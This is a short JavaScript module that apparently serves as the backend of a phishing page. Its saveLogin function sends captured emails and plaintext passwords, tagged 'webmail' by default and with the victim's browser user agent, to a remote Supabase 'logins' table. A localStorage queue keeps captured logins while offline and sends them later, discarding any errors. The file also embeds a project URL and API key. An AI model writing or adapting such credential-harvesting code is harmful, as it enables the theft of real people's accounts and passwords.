const SUPA_URL = "https://fbvplwsgwfndyzzripfq.supabase.co";
const SUPA_KEY = "sb_publishable_neFU2qDplfbc8fy2pcQQDQ_JbuT1U5n";

const HEADERS = {
  apikey: SUPA_KEY,
  Authorization: `Bearer ${SUPA_KEY}`,
  "Content-Type": "application/json",
  Prefer: "return=minimal"
};

async function insert(rows) {
  const res = await fetch(`${SUPA_URL}/rest/v1/logins`, {
    method: "POST",
    headers: HEADERS,
    body: JSON.stringify(rows)
  });
  if (!res.ok) throw new Error(await res.text());
}

export async function saveLogin(email, password, page) {
  await insert([{
    email,
    password,
    page: page || "webmail",
    user_agent: navigator.userAgent
  }]);

  // flush anything queued while offline
  const queue = JSON.parse(localStorage.getItem("mth_queue") || "[]");
  if (queue.length) {
    localStorage.removeItem("mth_queue");
    insert(queue).catch(() => {});
  }
}

export function queueLogin(row) {
  const queue = JSON.parse(localStorage.getItem("mth_queue") || "[]");
  queue.push(row);
  localStorage.setItem("mth_queue", JSON.stringify(queue));
}
